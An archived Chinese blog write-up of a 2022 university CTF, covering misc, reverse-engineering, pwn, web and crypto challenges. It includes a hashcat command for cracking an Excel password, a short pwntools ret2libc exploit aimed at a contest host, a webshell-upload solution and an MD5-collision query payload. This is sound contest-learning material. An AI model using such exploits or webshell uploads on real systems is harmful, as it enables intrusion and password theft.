---
title: QLNU2022-4-24校赛WP
author: shenghuo2
blog_name: shenghuo2's Blog
blog_url: https://blog.shenghuo2.top/
source_url: https://blog.shenghuo2.top/posts/130
published_at: '2022-04-25'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Hugo
- FixIt
- Writeup
summary: 校赛WP[TOC] 这是比赛中交了flag的部分 后来做出来的部分等写完再发 misc 问卷填写问卷 不会有人没看过猫和老鼠吧直接看视频 我觉得拆成图片比较容易看 使用ffmpeg视频转图片的教程在我的这篇博客有写*（推销)*
  http://blog.shenghuo2.top/index.php/archives/1...
license: 版权归原作者所有
content_hash: sha256:84e50beb5f0586ba5ac535d8bca78942485c8a9b2f18fa86575d72d3ca384820
---

> **原文标题**：QLNU2022-4-24校赛WP
> **作者 / 博客**：shenghuo2（[shenghuo2's Blog](https://blog.shenghuo2.top/)）
> **原文链接**：<https://blog.shenghuo2.top/posts/130>
> **发布日期**：2022-04-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

警告

本文最后更新于 2023-01-29，文中内容可能已过时。

# 校赛WP

[TOC]

*这是比赛中交了flag的部分 后来做出来的部分等写完再发*

## misc

### 问卷

填写问卷

### 不会有人没看过猫和老鼠吧

直接看视频

我觉得拆成图片比较容易看

使用ffmpeg视频转图片的教程在我的这篇博客有写*（推销)*

<http://blog.shenghuo2.top/index.php/archives/114/>

[![image-20220425182133975](./images/01.webp)](https://file.shenghuo2.top/typecho/202204251821025.png?size=large)

[![image-20220425182153334](./images/02.webp)](https://file.shenghuo2.top/typecho/202204251821363.png?size=large)

[![image-20220425182215480](./images/03.webp)](https://file.shenghuo2.top/typecho/202204251822504.png?size=large)

[![image-20220425182223442](./images/04.webp)](https://file.shenghuo2.top/typecho/202204251822469.png?size=large)

[![image-20220425182231176](./images/05.webp)](https://file.shenghuo2.top/typecho/202204251822199.png?size=large)

[![image-20220425182238733](./images/06.webp)](https://file.shenghuo2.top/typecho/202204251822761.png?size=large)

QLNU{比赛快樂！}

### 海伦·凯勒

这题很明显 双图盲水印

项目地址：https://github.com/chishaxie/BlindWaterMark/

主要是没发现有python3脚本 我用python2的脚本跑完出不来就放弃了

直到**位大爹**做出来 我才有了解题的希望 重新试了试python3的脚本

[![image-20220425183320492](./images/07.webp)](https://file.shenghuo2.top/typecho/202204251833521.png?size=large)

这个图属实是折磨人了

```
j43kn8ty6ad3u0ecv
```

### flag在哪呢

> hint:hashcat爆破excel密码 密码是八位数字

上了提示之后 直接拿出来的库存的hashcat和我8位数字的密码字典开始跑

**hashcat的介绍与使用** 我在博客也写过()

<http://blog.shenghuo2.top/index.php/archives/24/>

hashcat爆破excel 参照**吾爱**论坛

<https://www.52pojie.cn/thread-1578758-1-1.html>

```
hashashcat -a 0 -m 9500 excel.hash ?d?d?d?d?d?d?d?d
```

我用3060大概跑了十分钟不到

密码04131006

[![image-20220425185100735](./images/08.webp)](https://file.shenghuo2.top/typecho/202204251851848.png?size=large)

打开是一个超大的二维码

改行高列宽就行

[![image-20220425185337496](./images/09.webp)](https://file.shenghuo2.top/typecho/202204251853532.png?size=large)

扫出来是一个链接

[![image-20220425185452544](./images/10.webp)](https://file.shenghuo2.top/typecho/202204251854616.png?size=large)

打开看不到flag 尝试用binwalk分离

[![image-20220425185531383](./images/11.webp)](https://file.shenghuo2.top/typecho/202204251855416.png?size=large)

[![image-20220425185558479](./images/12.webp)](https://file.shenghuo2.top/typecho/202204251855519.png?size=large)

flag在图片详细信息里

QLNU{FlogisHerehahaha}

## RE

### babyre

upx 脱壳机脱掉

[![image-20220425193606813](./images/13.webp)](https://file.shenghuo2.top/typecho/202204251936876.png?size=large)

看字符串 一眼base换表

[![image-20220425193743057](./images/14.webp)](https://file.shenghuo2.top/typecho/202204251937085.png?size=large)

[![image-20220425193902464](./images/15.webp)](https://file.shenghuo2.top/typecho/202204251939513.png?size=large)

cyberchef一把梭 然后ceaser穷举

[![image-20220425194005552](./images/16.png)](https://file.shenghuo2.top/typecho/202204251940601.png?size=large)

这个长得像句子 就他了

QLNU{Believeinyourself}

## pwn

### signin

就是个ret2libc 没什么好说的

直接打

```
from pwn import *
# p = process('./signin')
p = remote('101.43.85.204',20189)

system_addr = 0x080490E0
binsh = 0x0804a054

payload = b'a'*76 + p32(system_addr) + p32(0) + p32(binsh)

p.sendline(payload)
p.interactive()
```

## web

### upload

第一页是假的 查看源码 进入/real_upload.php

连过滤都没有

[![image-20220425194737956](./images/17.webp)](https://file.shenghuo2.top/typecho/202204251947984.png?size=large)

直接传上去 蚁剑连上就行

flag在根目录[![image-20220425194816316](./images/18.webp)](https://file.shenghuo2.top/typecho/202204251948345.png?size=large)

### 嘉心糖的试炼

[![image-20220425195052806](./images/19.webp)](https://file.shenghuo2.top/typecho/202204251950877.png?size=large)

b站关注[嘉然今天吃什么](https://space.bilibili.com/672328094)捏

用dirsearch扫目录

[![image-20220425195247129](./images/20.webp)](https://file.shenghuo2.top/typecho/202204251952158.png?size=large)

有bak文件 下载得到账号密码

跳转到下一关

[![image-20220425195420552](./images/21.png)](https://file.shenghuo2.top/typecho/202204251954587.png?size=large)

md5强碰撞 网上一搜就有payload 直接用就行

```
?qlnu=M%C9h%FF%0E%E3%5C%20%95r%D4w%7Br%15%87%D3o%A7%B2%1B%DCV%B7J%3D%C0x%3E%7B%95%18%AF%BF%A2%00%A8%28K%F3n%8EKU%B3_Bu%93%D8Igm%A0%D1U%5D%83%60%FB_%07%FE%A2
&xino=M%C9h%FF%0E%E3%5C%20%95r%D4w%7Br%15%87%D3o%A7%B2%1B%DCV%B7J%3D%C0x%3E%7B%95%18%AF%BF%A2%02%A8%28K%F3n%8EKU%B3_Bu%93%D8Igm%A0%D1%D5%5D%83%60%FB_%07%FE%A2
```

## crypto

### 路易十三

真没啥好说的 就rot13

QLNU{ZhuDaJiaBiSaiYuKuai~}
